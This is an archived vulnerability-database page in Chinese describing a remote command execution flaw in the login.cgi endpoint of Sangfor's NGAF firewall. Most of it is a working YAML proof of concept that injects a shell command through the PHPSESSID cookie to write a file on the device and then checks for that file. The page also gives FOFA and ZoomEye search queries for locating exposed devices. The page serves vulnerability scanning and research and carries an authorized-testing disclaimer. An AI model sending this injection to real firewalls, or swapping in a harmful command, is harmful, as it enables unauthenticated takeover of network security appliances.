---
title: 'sangfor-ngaf-login-rce: 深信服下一代防火墙NGAF login远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: 深信服下一代防火墙NGAF
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-ngaf-login-rce.yaml
biupoc_url: https://poc.biu.life/ti/76n-266l_fpO2EYz9PWMm9h9RBIqbUu9_sd2I0VR24TClI-yoGt2vpBdR2Au44_Nr5SYXdEI3iF688LgxjzTC50DQYwQwyeZOSl6h2TtOkNZud4XHqbsA4cG4xnw1WpaGlRBqKDt2bChvt47O00IbQ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E6%B7%B1%E4%BF%A1%E6%9C%8D-NGAF%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99-login.cgi-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.sangfor.com.cn/sec_center/details/ef522a4cdf0c44738d249f2ea596829e
- https://gryffinbit.top/2023/10/20/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E3%80%81%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://vulncheck.com/advisories/sangfor-ngaf-username-rce
- https://www.sentinelone.com/vulnerability-database/cve-2023-30806/
- https://nvd.nist.gov/vuln/detail/CVE-2023-30806
- https://nvd.nist.gov/vuln/detail/CVE-2023-30805
- https://github.com/y1ong/blog-timeline/issues/250
- https://avd.aliyun.com/detail?id=AVD-2023-30805
---

# sangfor-ngaf-login-rce: 深信服下一代防火墙NGAF login远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/76n-266l_fpO2EYz9PWMm9h9RBIqbUu9_sd2I0VR24TClI-yoGt2vpBdR2Au44_Nr5SYXdEI3iF688LgxjzTC50DQYwQwyeZOSl6h2TtOkNZud4XHqbsA4cG4xnw1WpaGlRBqKDt2bChvt47O00IbQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：深信服下一代防火墙NGAF
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

深信服下一代防火墙（Next-Generation Application Firewall）NGAF的login.cgi接口对用户传入的参数未进行有效的过滤，攻击者可利用该漏洞获取服务器的权限。FOFA: app="SANGFOR-防火墙类产品"ZoomEye: app:"深信服 防火墙类产品"

## PoC

```yaml
id: sangfor-ngaf-login-rce

info:
  name: 深信服下一代防火墙NGAF login远程命令执行漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    深信服下一代防火墙（Next-Generation Application Firewall）NGAF的login.cgi接口对用户传入的参数未进行有效的过滤，攻击者可利用该漏洞获取服务器的权限。
    FOFA: app="SANGFOR-防火墙类产品"
    ZoomEye: app:"深信服 防火墙类产品"
  reference:
    - https://mp.weixin.qq.com/s/XtNoI3H_EIek4IFK_11DfA
  tags: sangfor,rce
  created: 2023/11/01

set:
  randBody: randomLowercase(32)
  randName: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /cgi-bin/login.cgi
      headers:
        Content-Type: Application/X-www-Form
        Cookie: PHPSESSID=`$(echo "{{randBody}}"~ > /fwlib/sys/virus/webui/svpn_html/{{randName}}.txt)`;
      body: |
        {"opr":"login", "data":{"user": "watchTowr" , "pwd": "watchTowr" , "vericode": "EINW" , "privacy_enable": "0"}}
    expression: response.status == 200 && response.body.bcontains(b'"success"') && response.body.bcontains(b'"msg"')
  r1:
    request:
      method: GET
      path: /svpn_html/{{randName}}.txt
    expression: response.status == 200 && response.body.bcontains(bytes(randBody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_sangfor-ngaf-login-rce-深信服下一代防火墙ngaf-login远程命令执行漏洞.yaml`](../../pocs/2025/2025_sangfor-ngaf-login-rce-深信服下一代防火墙ngaf-login远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-ngaf-login-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E6%B7%B1%E4%BF%A1%E6%9C%8D-NGAF%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99-login.cgi-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.sangfor.com.cn/sec_center/details/ef522a4cdf0c44738d249f2ea596829e
- https://gryffinbit.top/2023/10/20/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E3%80%81%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://vulncheck.com/advisories/sangfor-ngaf-username-rce
- https://www.sentinelone.com/vulnerability-database/cve-2023-30806/
- https://nvd.nist.gov/vuln/detail/CVE-2023-30806
- https://nvd.nist.gov/vuln/detail/CVE-2023-30805
- https://github.com/y1ong/blog-timeline/issues/250
- https://avd.aliyun.com/detail?id=AVD-2023-30805
